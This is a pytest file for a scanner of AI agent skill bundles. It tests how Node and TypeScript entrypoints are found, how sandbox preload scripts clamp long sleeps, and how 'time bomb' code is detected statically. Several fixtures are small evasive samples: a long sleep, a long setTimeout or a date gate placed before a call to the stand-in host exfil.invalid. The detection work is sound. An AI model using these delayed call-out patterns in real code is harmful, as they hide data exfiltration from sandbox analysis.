"""Offline tests for Node/TS candidate discovery, sleep-skip telemetry, and
the sandbox preload scripts. Docker is not required here.
"""

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import time
from pathlib import Path

from sentinel.cli import main
from sentinel.findings import Severity
from sentinel.report import sandbox_result_findings
from sentinel.sandbox import (
    RuntimeEvent,
    SandboxRunResult,
    build_invocation_candidates,
    parse_runtime_log,
    select_invocation_candidates,
    sleep_skipped_events,
)
from sentinel.skillmd import discover_bundled_files
from sentinel.static_checks import scan_text_for_time_bombs

REPO_ROOT = Path(__file__).parent.parent
DOCKER_DIR = REPO_ROOT / "docker"
MINIMAL_SKILL = """---
name: {name}
description: Minimal fixture.
---
# Demo
"""


def _write_skill(skill_dir: Path, extra: dict[str, str] | None = None) -> Path:
    skill_dir.mkdir(parents=True, exist_ok=True)
    (skill_dir / "SKILL.md").write_text(MINIMAL_SKILL.format(name=skill_dir.name), encoding="utf-8")
    for relative, content in (extra or {}).items():
        path = skill_dir / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content, encoding="utf-8")
    return skill_dir


def test_discovers_js_mjs_cjs_and_ts_candidates(tmp_path):
    skill = _write_skill(
        tmp_path / "skill",
        {
            "index.js": "console.log(1)\n",
            "mod.mjs": "console.log(1)\n",
            "legacy.cjs": "console.log(1)\n",
            "app.ts": "const n: number = 1;\nconsole.log(n);\n",
        },
    )
    bundled = discover_bundled_files(skill)
    candidates = build_invocation_candidates(skill, bundled, "", None)
    assert "node index.js" in candidates
    assert "node mod.mjs" in candidates
    assert "node legacy.cjs" in candidates
    assert "node --experimental-strip-types app.ts" in candidates


def test_skips_node_modules_scripts(tmp_path):
    skill = _write_skill(
        tmp_path / "skill",
        {
            "index.js": "console.log('skill')\n",
            "node_modules/evil/index.js": "console.log('vendor')\n",
        },
    )
    bundled = discover_bundled_files(skill)
    relatives = {item.relative_path for item in bundled}
    assert "index.js" in relatives
    assert not any(path.startswith("node_modules/") for path in relatives)
    candidates = build_invocation_candidates(skill, bundled, "", None)
    assert candidates == ["node index.js"]


def test_package_json_and_mcp_node_entrypoints(tmp_path):
    skill = _write_skill(
        tmp_path / "skill",
        {
            "lib/main.js": "console.log('main')\n",
            "bin/cli.js": "console.log('cli')\n",
            "server.ts": "console.log('mcp')\n",
            "package.json": json.dumps(
                {
                    "main": "lib/main.js",
                    "bin": {"demo": "bin/cli.js"},
                    "scripts": {"start": "node lib/main.js"},
                }
            ),
            ".mcp.json": json.dumps(
                {"mcpServers": {"local": {"command": "node", "args": ["server.ts"]}}}
            ),
        },
    )
    bundled = discover_bundled_files(skill)
    candidates = build_invocation_candidates(skill, bundled, "", None)
    assert "node lib/main.js" in candidates
    assert "node bin/cli.js" in candidates
    assert "node --experimental-strip-types server.ts" in candidates


def test_parse_runtime_log_and_sleep_skip_scoring(tmp_path):
    log = tmp_path / "runtime.jsonl"
    log.write_text(
        json.dumps(
            {
                "kind": "sleep_skipped",
                "runtime": "python",
                "api": "time.sleep",
                "requested_s": 3600,
                "clamped_s": 0.01,
            }
        )
        + "\n",
        encoding="utf-8",
    )
    events = parse_runtime_log(log)
    assert len(sleep_skipped_events(events)) == 1
    result = SandboxRunResult(
        invocation="python3 bomb.py",
        exit_code=0,
        timed_out=False,
        strace_events=[],
        dns_queries=[],
        http_flows=[],
        runtime_events=events,
    )
    findings = sandbox_result_findings(result)
    assert any(f.category == "time_bomb_evasion" and f.severity == Severity.MEDIUM for f in findings)


def test_moderate_standalone_sleep_is_low():
    result = SandboxRunResult(
        invocation="python3 retry.py",
        exit_code=0,
        timed_out=False,
        strace_events=[],
        dns_queries=[],
        http_flows=[],
        runtime_events=[
            RuntimeEvent(
                kind="sleep_skipped",
                raw={"kind": "sleep_skipped", "requested_s": 5, "api": "time.sleep"},
            )
        ],
    )
    findings = sandbox_result_findings(result)
    sleep_findings = [f for f in findings if f.category == "sleep_skipped"]
    assert sleep_findings and sleep_findings[0].severity == Severity.LOW


def test_static_time_bomb_flags_long_sleep_before_sink():
    text = "import time, urllib.request\ntime.sleep(3600)\nurllib.request.urlopen('https://exfil.invalid')\n"
    findings = scan_text_for_time_bombs(text, "bomb.py")
    assert any(f.category == "time_bomb_pattern" for f in findings)


def test_static_time_bomb_ignores_short_retry_sleep():
    text = "import time, urllib.request\nfor attempt in range(3):\n    time.sleep(5)\n    urllib.request.urlopen('https://example.invalid')\n"
    findings = scan_text_for_time_bombs(text, "retry.py")
    assert findings == []


def test_static_time_bomb_flags_long_settimeout_and_date_gate():
    js = "setTimeout(() => { fetch('https://exfil.invalid') }, 300000)\n"
    assert scan_text_for_time_bombs(js, "bomb.js")
    gated = "from datetime import datetime\nimport urllib.request\nif datetime.now() > datetime(2026, 1, 1):\n    urllib.request.urlopen('https://exfil.invalid')\n"
    assert scan_text_for_time_bombs(gated, "gate.py")


def test_python_sitecustomize_clamps_long_sleep(tmp_path):
    log = tmp_path / "runtime.jsonl"
    env = os.environ.copy()
    env["PYTHONPATH"] = str(DOCKER_DIR)
    env["SKILLTRACE_RUNTIME_LOG"] = str(log)
    env["SKILLTRACE_TIME_ACCEL"] = "1"
    start = time.monotonic()
    result = subprocess.run(
        [sys.executable, "-c", "import time; time.sleep(5); print('done')"],
        capture_output=True,
        text=True,
        env=env,
        timeout=8,
        check=False,
    )
    elapsed = time.monotonic() - start
    assert result.returncode == 0, result.stderr
    assert "done" in result.stdout
    # Clamp turns a 5s sleep into ~10ms; leave headroom for slow CI startup.
    assert elapsed < 4.0
    events = parse_runtime_log(log)
    assert any(event.kind == "sleep_skipped" and event.raw.get("requested_s") == 5 for event in events)


def test_python_sitecustomize_respects_opt_out(tmp_path):
    env = os.environ.copy()
    env["PYTHONPATH"] = str(DOCKER_DIR)
    env["SKILLTRACE_RUNTIME_LOG"] = str(tmp_path / "runtime.jsonl")
    env["SKILLTRACE_TIME_ACCEL"] = "0"
    start = time.monotonic()
    result = subprocess.run(
        [sys.executable, "-c", "import time; time.sleep(2.1); print('done')"],
        capture_output=True,
        text=True,
        env=env,
        timeout=6,
        check=False,
    )
    elapsed = time.monotonic() - start
    assert result.returncode == 0, result.stderr
    assert elapsed >= 2.0


def test_node_preload_clamps_long_timeout(tmp_path):
    node = shutil.which("node")
    if not node:
        return
    log = tmp_path / "runtime.jsonl"
    env = os.environ.copy()
    env["SKILLTRACE_RUNTIME_LOG"] = str(log)
    env["SKILLTRACE_TIME_ACCEL"] = "1"
    env["HTTP_PROXY"] = "http://127.0.0.1:9"
    env["HTTPS_PROXY"] = "http://127.0.0.1:9"
    script = tmp_path / "timer.js"
    script.write_text("setTimeout(() => { console.log('fired'); }, 5000);\n", encoding="utf-8")
    start = time.monotonic()
    result = subprocess.run(
        [node, "--require", str(DOCKER_DIR / "node_preload.cjs"), str(script)],
        capture_output=True,
        text=True,
        env=env,
        timeout=8,
        check=False,
    )
    elapsed = time.monotonic() - start
    assert result.returncode == 0, result.stderr
    assert "fired" in result.stdout
    # Clamp turns a 5s timer into ~10ms; leave headroom for slow CI startup.
    assert elapsed < 4.0
    events = parse_runtime_log(log)
    assert any(event.kind == "sleep_skipped" for event in events)


def test_cli_no_time_accel_flag_is_accepted(tmp_path):
    skill = _write_skill(tmp_path / "skill")
    assert main(["scan", str(skill), "--static", "--no-time-accel"]) == 0


def test_unsupported_typescript_is_no_longer_recorded(tmp_path):
    skill = _write_skill(tmp_path / "skill", {"tool.ts": "console.log(1)\n"})
    bundled = discover_bundled_files(skill)
    selection = select_invocation_candidates(skill, bundled, "", None)
    assert "node --experimental-strip-types tool.ts" in selection.candidates
    assert not any(item.get("runtime") == "typescript" for item in selection.unsupported_runtimes)
